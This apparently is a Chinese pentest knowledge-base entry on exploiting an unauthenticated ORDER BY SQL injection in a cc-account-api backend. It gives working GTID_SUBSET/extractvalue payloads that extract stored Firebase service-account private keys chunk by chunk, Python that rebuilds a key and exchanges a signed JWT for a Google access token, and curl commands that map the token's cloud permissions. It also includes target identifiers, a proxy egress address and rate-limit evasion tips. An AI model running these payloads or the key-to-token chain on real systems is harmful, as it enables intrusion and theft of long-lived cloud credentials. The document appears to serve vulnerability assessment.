# cc-account-api 后端库明文存 Firebase 服务账号私钥 → 未授权注入提取 → 兑换 Google access_token

> 注入本身见 KB `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`（id 590）。
> 本条只讲「从库里把长期私钥拖出来并证明它可用」这一段；同族其他凭据表（system_oper_log 类）见 id 650/651。

## 0. 一句话

`cc-account-center`.common_firebase_admin_sdk 明文保存 5 份 Firebase 服务账号 PKCS#8 RSA-2048 私钥；用同一个未授权 `sort` 注入的 GTID_SUBSET 报错通道按 120 字符/发即可整份取出，离线签 RS256 JWT 换取真实 Google access_token（实测项目级只读）。

## 1. 前置条件

- 目标为 cc-account-api 部署的账号后端，存在 `POST /api/agent/teamDetailDay` 且 `sort` 可注入（判据：`sort=desc'` → 500 + MySQL 1064，回显 `order by ... desc'`）。
- **无需**账号 / 会话 / Cookie / Token；query `sign` 固定 `md5("") = d41d8cd98f00b204e9800998ecf8427e`（中间件不校验）；body `sign = md5(f"{ms},{uid},{search}")`，例 `AUTO,64099670,0 → 97b124c04a83cfde5404e85c185bafdc`；**sort 不在签名覆盖范围，改 sort 不用重签**。
- uid 无需真实存在，注入发生在 ORDER BY 解析期。
- 出口：本条实测经 `socks5h://127.0.0.1:10808`（出口 207.148.98.54），UA 用 Android Chrome/120。同应用的 `share.*` 域名在该出口有 CF 1015 限速，**优先用 `acc.*`**，串行 ≥7s/发。
- 目标表可跨库直读（同一 MySQL 实例内 `cc-account-center` 与业务库并存，无需跨实例凭据）。

## 2. 复现步骤

### 2.0 基线（必须做）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: <TARGET_HOST>
User-Agent: Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-05&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `200 / 53B`：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 2.1 注入判定

只把 `sort` 改成 `desc'`，其余（含两个 sign）一字不动：

```
500 PDOException SQLSTATE[42000] 1064 ... near '' limit 10 offset 0
... (SQL: select * from `...` where (...) order by agent_level_1 desc' limit 10 offset 0)
```

### 2.2 侦察凭据表（GTID_SUBSET 报错通道）

`GTID_SUBSET()` 对非法 GTID 串会抛出 `Malformed GTID set specification '<内容>'`，内容长度可达 120 字符，是最省发的读取通道（比 extractvalue 的 30 字符更长）。

```http
sort=desc,extractvalue(1,concat(0x7e,substr((GTID_SUBSET(concat(0x7e,substr((select concat_ws(0x7c,count(*),max(length(private_key)),min(id),max(id)) from `cc-account-center`.common_firebase_admin_sdk),1,120)),1)),1,1)))
```

实测回显：

```
500 Malformed GTID set specification '~5|1732|27|31'.
```

判读：`5` 行、最大长度 `1732` 字符、id 区间 `27..31`。

> 报错由内层 `GTID_SUBSET` 抛出；外层 `extractvalue` 包装是实测载荷形态，可原样复用。若目标过滤了 `extractvalue`，先单独试 `sort=desc,GTID_SUBSET(concat(0x7e,(select...)),1)`。

### 2.3 分片取私钥

把内层 select 换成单行私钥，外层 `substr(...,N,120)`，N = 1, 121, 241, ..., 1681（1732 字符共 15 发）：

```http
sort=desc,extractvalue(1,concat(0x7e,substr((GTID_SUBSET(concat(0x7e,substr((select private_key from `cc-account-center`.common_firebase_admin_sdk where id=<ID>),<N>,120)),1)),1,1)))
```

每发从响应里 `'~<120字符>'` 提取分片，按 N 顺序拼接。实测 id=27 得 1732/1732 字符。

### 2.4 还原并校验私钥

库内换行是**字面 `\n`（反斜杠 + n）**，需替换为真换行：

```python
pem = "".join(chunks).replace("\\n", "\n")
open("sa.pem", "w").write(pem)
```

```python
from cryptography.hazmat.primitives.serialization import load_pem_private_key
k = load_pem_private_key(pem.encode(), password=None)
print("KEY_OK", k.key_size)   # KEY_OK 2048
```

判据：PEM 以 `-----BEGIN PRIVATE KEY-----` 开头（PKCS#8），`key_size == 2048`。

### 2.5 兑换 Google access_token

服务账号 JWT 三件套（RS256）：

```python
import base64, json, time, requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

key = load_pem_private_key(pem.encode(), password=None)
header  = {"alg": "RS256", "typ": "JWT"}
claims  = {
    "iss":   "<client_email>@<project_id>.iam.gserviceaccount.com",
    "scope": "https://www.googleapis.com/auth/cloud-platform",
    "aud":   "https://oauth2.googleapis.com/token",
    "iat":   int(time.time()),
    "exp":   int(time.time()) + 3600,
}
si = b64u(json.dumps(header, separators=(",",":")).encode()) + b"." + \
     b64u(json.dumps(claims, separators=(",",":")).encode())
sig = key.sign(si, padding.PKCS1v15(), hashes.SHA256())
jwt = (si + b"." + b64u(sig)).decode()

r = requests.post("https://oauth2.googleapis.com/token",
                  data={"grant_type": "urn:ietf:params:oauth:grant-type:jwt-bearer",
                        "assertion": jwt}, timeout=20, verify=True)
print(r.status_code, r.text[:200])
```

期望：

```json
HTTP 200 {"access_token":"ya29.c....","expires_in":3599,"token_type":"Bearer"}
```

> client_email 与 project_id 可由表内同行的 client_email / project_id 列直接读出（或按 `firebase-adminsdk-<suffix>@<pid>.iam.gserviceaccount.com` 形态拼）。

### 2.6 量权限面（Bearer，全部只读 GET）

```bash
TOKEN=ya29.c....

curl -s -H "Authorization: Bearer $TOKEN" https://cloudresourcemanager.googleapis.com/v1/projects/<pid>
curl -s -H "Authorization: Bearer $TOKEN" https://firebase.googleapis.com/v1beta1/projects/<pid>
curl -s -H "Authorization: Bearer $TOKEN" "https://storage.googleapis.com/storage/v1/b?project=<pid>"
curl -s -H "Authorization: Bearer $TOKEN" https://firebasehosting.googleapis.com/v1beta1/projects/<pid>/sites
curl -s -X POST -H "Authorization: Bearer $TOKEN" https://cloudresourcemanager.googleapis.com/v1/projects/<pid>:getIamPolicy
```

实测结果（该服务账号，项目 nb9go-e94fa）：

| 端点 | 结果 |
|---|---|
| `projects.get` | 200 `{"projectNumber":"139268341033","name":"NB9go","lifecycleState":"ACTIVE"}` |
| `firebase.projects.get` | 200 `{"displayName":"NB9go","resources":{"hostingSite":"<pid>"}}` |
| `storage.buckets.list` | 200（桶为空） |
| `hosting.sites.list` | 200（唯一 DEFAULT_SITE `https://<pid>.web.app`） |
| `remoteConfig` | 200 `{}` |
| `getIamPolicy` | 403 The caller does not have permission |
| secretmanager / cloudfunctions / run / firestore / firebasedatabase / artifactregistry | 403 **SERVICE_DISABLED** |

**关键区分**：`SERVICE_DISABLED` 表示该项目根本没启用该服务（不是权限不足），不能据此判断服务账号权限宽度；`403 permission` 才是权限边界。

## 3. 判据 / 证伪

- 成立链：`sort=desc'` → 500/1064 且回显注入片段；GTID_SUBSET 回 `~5|1732|27|31`；分片拼接后总长 = 1732 且 `load_pem_private_key` 成功；token 端点 200。
- 任一环节失败即本结论不成立：
  - token 端点 400/401 `invalid_grant` → 私钥无效/被轮换；
  - 2.6 中任一「200」端点实际 403 → 权限面判断错误；
  - 表内行数/长度不是 5/1732 → 目标数据形态不同（仍可能有私钥，按实际长度重算分片数）。

## 4. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 200 空 list | sort 被应用层黑名单静默吞掉（KB 590 §6：`user()`/`@@`/`load_file` 会被拦），不是无注入；本条目标 `GTID_SUBSET`/`extractvalue` 未被拦 |
| 500 但报错串不足 120 字符 | 分片中含被转义字符/截断，缩小步长（60/80）或对该片 `hex()` 后取 |
| 私钥解析失败 | 漏还原字面 `\n`、分片重叠/缺失 1 字符、或把响应 HTML 一起拼进去 |
| token 400 `invalid_grant` | 私钥拼错、系统时钟偏差 >5 分钟、client_email 与私钥不匹配、key 已被删除 |
| CF 1015 / 1020 | 该出口被限速/封禁；换出口，`acc.*` 优先，串行 ≥7s |
| 表不存在 | 换租户部署时库名/表名可能不同，先用 information_schema 枚举 `%firebase%` |

## 5. 危害定级说明

定级 high 的依据是**凭据泄露面**：生产库明文长期私钥 + 未授权可批量提取 + 同表覆盖 5 个 Firebase 项目（可逐个换 token 复验）。但单个项目的实际权限为项目级只读且云服务未启用，**不能**直接由此拿到生产服务器权限，别在报告里夸大。